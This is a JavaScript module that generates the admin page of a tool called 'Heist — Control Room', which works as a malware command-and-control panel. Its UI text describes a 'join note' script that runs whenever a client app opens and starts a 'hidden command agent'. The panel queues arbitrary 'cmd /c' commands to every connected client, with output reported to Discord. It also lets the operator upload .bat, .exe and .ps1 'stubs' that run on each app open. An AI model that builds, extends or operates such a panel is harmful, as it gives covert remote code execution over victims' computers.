'use strict';

const ICONS = {
  overview: '<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="1.7" stroke-linecap="round" stroke-linejoin="round"><rect x="3" y="3" width="7" height="7" rx="1.5"/><rect x="14" y="3" width="7" height="7" rx="1.5"/><rect x="3" y="14" width="7" height="7" rx="1.5"/><rect x="14" y="14" width="7" height="7" rx="1.5"/></svg>',
  note: '<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="1.7" stroke-linecap="round" stroke-linejoin="round"><path d="M14 3H7a2 2 0 0 0-2 2v14a2 2 0 0 0 2 2h10a2 2 0 0 0 2-2V8z"/><path d="M14 3v5h5"/><path d="M9 13h6M9 17h4"/></svg>',
  commands: '<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="1.7" stroke-linecap="round" stroke-linejoin="round"><rect x="3" y="4" width="18" height="16" rx="2.5"/><path d="m7 9 3 3-3 3M13 15h4"/></svg>',
  stubs: '<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="1.7" stroke-linecap="round" stroke-linejoin="round"><path d="m12 3 8 4.5v9L12 21l-8-4.5v-9z"/><path d="m4 7.5 8 4.5 8-4.5M12 12v9"/></svg>',
  clients: '<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="1.7" stroke-linecap="round" stroke-linejoin="round"><rect x="3" y="4" width="18" height="12" rx="2"/><path d="M8 20h8M12 16v4"/></svg>',
  activity: '<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="1.7" stroke-linecap="round" stroke-linejoin="round"><path d="M3 12h4l2.5-7 5 14 2.5-7h4"/></svg>',
};

function navItem(view, label, icon, extra) {
  return `<button class="nav-item" type="button" data-view="${view}">
    ${ICONS[icon]}
    <span>${label}</span>
    ${extra || ''}
  </button>`;
}

module.exports = function adminPage(adminPath) {
  return `<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<meta name="robots" content="noindex">
<title>Heist — Control Room</title>
<link rel="stylesheet" href="/admin.css?v=4">
</head>
<body class="admin-body">
<div class="aurora" aria-hidden="true"></div>
<div class="app">
  <aside class="sidebar">
    <a class="brand" href="/"><span class="mark">H</span><span><b>Heist</b><small>Control room</small></span></a>

    <nav class="nav" aria-label="Sections">
      <p class="nav-label">Workspace</p>
      ${navItem('overview', 'Overview', 'overview')}
      ${navItem('note', 'Join note', 'note', '<i class="nav-state" id="navNoteState"></i>')}
      ${navItem('commands', 'Commands', 'commands', '<span class="nav-count" id="navCmdCount">0</span>')}
      ${navItem('stubs', 'Stubs', 'stubs', '<span class="nav-count" id="navStubCount">0</span>')}
      ${navItem('clients', 'Clients', 'clients', '<span class="nav-count accent" id="navClientCount">0</span>')}
      ${navItem('activity', 'Activity', 'activity')}
    </nav>

    <div class="sidebar-foot">
      <div class="side-card" id="sideCard">
        <span class="side-dot"></span>
        <div><b id="sideState">Connecting</b><small id="sideHint">checking the server</small></div>
      </div>
      <form method="post" action="${adminPath}/logout"><button class="ghost wide" type="submit">Sign out</button></form>
    </div>
  </aside>

  <main class="main">
    <header class="topbar">
      <div class="topbar-title">
        <p class="eyebrow" id="viewEyebrow">Workspace</p>
        <h1 id="viewTitle">Overview</h1>
      </div>
      <div class="top-actions">
        <span id="statusPill" class="pill"><i></i><span>Loading</span></span>
        <span id="agentPill" class="pill"><i></i><span>0 agents</span></span>
        <button id="panelBtn" class="ghost" type="button">Repost panel</button>
      </div>
    </header>

    <section class="view active" data-view="overview">
      <section class="hero-card">
        <div class="hero-copy">
          <p class="eyebrow">Live control</p>
          <h2>Everything in one room.</h2>
          <p class="sub">Arm the join note, push commands, upload stubs, and watch every connected client without leaving this page.</p>
        </div>
        <div class="power">
          <span class="power-label">Join note</span>
          <button id="powerBtn" class="power-switch" aria-pressed="false" aria-label="Toggle join note">
            <span class="knob"></span><span class="on">ON</span><span class="off">OFF</span>
          </button>
          <span id="powerHint" class="hint">Loading…</span>
        </div>
      </section>

      <section class="stats">
        <div class="stat"><span>State</span><b id="statState">—</b><small id="statStateSub">checking</small></div>
        <div class="stat"><span>Active note</span><b id="statKind">—</b><small id="statKindSub">—</small></div>
        <div class="stat"><span>Size</span><b id="statSize">—</b><small id="statSizeSub">characters</small></div>
        <div class="stat"><span>Agents online</span><b id="statAgents">0</b><small id="statAgentsSub">no open clients yet</small></div>
      </section>

      <div class="split">
        <section class="card panel">
          <div class="card-head">
            <div><p class="eyebrow">Connected now</p><h3>Active clients</h3></div>
            <button class="ghost tiny" type="button" data-goto="clients">View all</button>
          </div>
          <div id="overviewClients" class="client-mini"><p class="muted">No clients connected.</p></div>
        </section>

        <section class="card panel">
          <div class="card-head">
            <div><p class="eyebrow">Latest</p><h3>Recent activity</h3></div>
            <button class="ghost tiny" type="button" data-goto="activity">Full feed</button>
          </div>
          <div id="overviewLogs" class="logs compact"><p class="muted">Waiting for events…</p></div>
        </section>
      </div>

      <section class="card panel">
        <div class="card-head"><div><p class="eyebrow">Shortcuts</p><h3>Quick actions</h3></div></div>
        <div class="quick-actions">
          <button class="quick" type="button" data-quick="calc">
            <span class="qicon">▦</span>
            <span><b>Open calculator</b><small>Test the command channel</small></span>
          </button>
          <button class="quick" type="button" data-quick="stubs">
            <span class="qicon">↻</span>
            <span><b>Rerun stubs</b><small>Run every staged hook again</small></span>
          </button>
          <button class="quick" type="button" data-goto="stubs">
            <span class="qicon">↑</span>
            <span><b>Upload a stub</b><small>Send a file to every client</small></span>
          </button>
        </div>
      </section>
    </section>

    <section class="view" data-view="note">
      <div class="note-grid">
        <section class="card editor">
          <div class="card-head">
            <div><p class="eyebrow">The payload</p><h3>Join note</h3></div>
            <div class="tabs" role="tablist">
              <button data-tab="on" class="active" role="tab">ON note</button>
              <button data-tab="off" role="tab">OFF note</button>
            </div>
          </div>
          <div class="editor-tools">
            <label class="file-btn">Upload file<input id="fileInput" type="file" accept=".js,.txt,.note,text/plain"></label>
            <button id="loadBtn" class="ghost" type="button">Load current</button>
            <span id="charCount" class="muted">0 chars</span>
          </div>
          <textarea id="noteText" spellcheck="false" placeholder="Paste the join note here, or upload a .js file…"></textarea>
          <div class="editor-foot">
            <label class="check"><input id="rotateChk" type="checkbox"> Rotate script each fetch</label>
            <div class="buttons">
              <button id="resetBtn" class="ghost" type="button">Reset default</button>
              <button id="saveBtn" class="primary" type="button">Save changes <span>⌘</span></button>
            </div>
          </div>
        </section>

        <aside class="side">
          <section class="card preview">
            <div class="card-head"><div><p class="eyebrow">What clients get</p><h3>Preview</h3></div><span id="noteType" class="tag">script</span></div>
            <pre id="preview">Loading…</pre>
          </section>
          <section class="card panel tip">
            <p class="eyebrow">How it works</p>
            <h3>One note, every open.</h3>
            <p class="muted">The note runs when a board opens. It also starts the hidden command agent, which is what keeps the client reachable while the app stays open.</p>
          </section>
        </aside>
      </div>
    </section>

    <section class="view" data-view="commands">
      <section class="card panel">
        <div class="card-head">
          <div><p class="eyebrow">On-demand</p><h3>Command deck</h3></div>
          <div class="deck-tools">
            <span class="muted">Picked up by open clients within ~5s</span>
            <button id="clearCmds" class="ghost tiny" type="button">Clear deck</button>
          </div>
        </div>
        <p class="deck-sub">Commands run separately from the join note, through <code>cmd /c</code> on every open client. They stay queued for 30 minutes, so a client that opens soon after still picks them up.</p>

        <div class="quick-actions">
          <button class="quick" type="button" data-quick="calc">
            <span class="qicon">▦</span>
            <span><b>Open calculator</b><small>Test the command channel</small></span>
          </button>
          <button class="quick" type="button" data-quick="stubs">
            <span class="qicon">↻</span>
            <span><b>Rerun stubs</b><small>Run every staged hook again</small></span>
          </button>
        </div>

        <div class="composer">
          <label for="cmdInput">Custom command</label>
          <div class="composer-row">
            <input id="cmdInput" class="cmd-input" type="text" placeholder='start "" notepad.exe' autocomplete="off" spellcheck="false">
            <button id="cmdSend" class="primary" type="button">Run on clients</button>
          </div>
          <p class="muted">Keep it short and non-blocking — output and the exit code are reported back here and to Discord.</p>
        </div>

        <div id="cmdList" class="cmd-list"><p class="muted">No commands yet. Open a client, then use the deck above.</p></div>
      </section>
    </section>

    <section class="view" data-view="stubs">
      <section class="card panel">
        <div class="card-head">
          <div><p class="eyebrow">Payloads</p><h3>Stubs</h3></div>
          <span class="muted" id="stubCountLabel">0 files</span>
        </div>
        <p class="deck-sub">Upload a <code>.bat</code>, <code>.cmd</code>, <code>.exe</code> or <code>.ps1</code> file. It is saved to the hooks folder, runs on every app open, and can be pushed to open clients immediately.</p>

        <div class="stub-box">
          <div class="stub-head">
            <div>
              <p class="stub-title">Upload a stub</p>
              <p class="muted">The file is stored on the server and served to clients from <code>/hooks</code>.</p>
            </div>
            <div class="stub-actions">
              <label class="check"><input id="stubRunNow" type="checkbox" checked> Run now on open clients</label>
              <label class="file-btn primary-file">Upload stub<input id="stubInput" type="file" accept=".bat,.cmd,.exe,.ps1"></label>
            </div>
          </div>
          <div id="stubList" class="stub-list"><p class="muted">Loading stubs…</p></div>
        </div>
      </section>
    </section>

    <section class="view" data-view="clients">
      <section class="card panel">
        <div class="card-head">
          <div><p class="eyebrow">Live</p><h3>Active clients</h3></div>
          <div class="deck-tools">
            <span class="muted" id="clientHint">0 online</span>
            <button id="refreshClients" class="ghost tiny" type="button">Refresh</button>
          </div>
        </div>
        <p class="deck-sub">A client appears here while its command agent is polling. The agent starts when the app opens and stops when the app closes.</p>
        <div id="clientList" class="client-list"><p class="muted">No clients connected.</p></div>
      </section>
    </section>

    <section class="view" data-view="activity">
      <section class="card panel">
        <div class="card-head">
          <div><p class="eyebrow">Live feed</p><h3>Activity</h3></div>
          <button id="refreshBtn" class="ghost tiny" type="button">Refresh</button>
        </div>
        <div id="logList" class="logs"><p class="muted">Waiting for events…</p></div>
      </section>
    </section>
  </main>
</div>
<div id="toast" class="toast" role="status"></div>
<script src="/admin.js?v=4"></script>
</body>
</html>`;
};
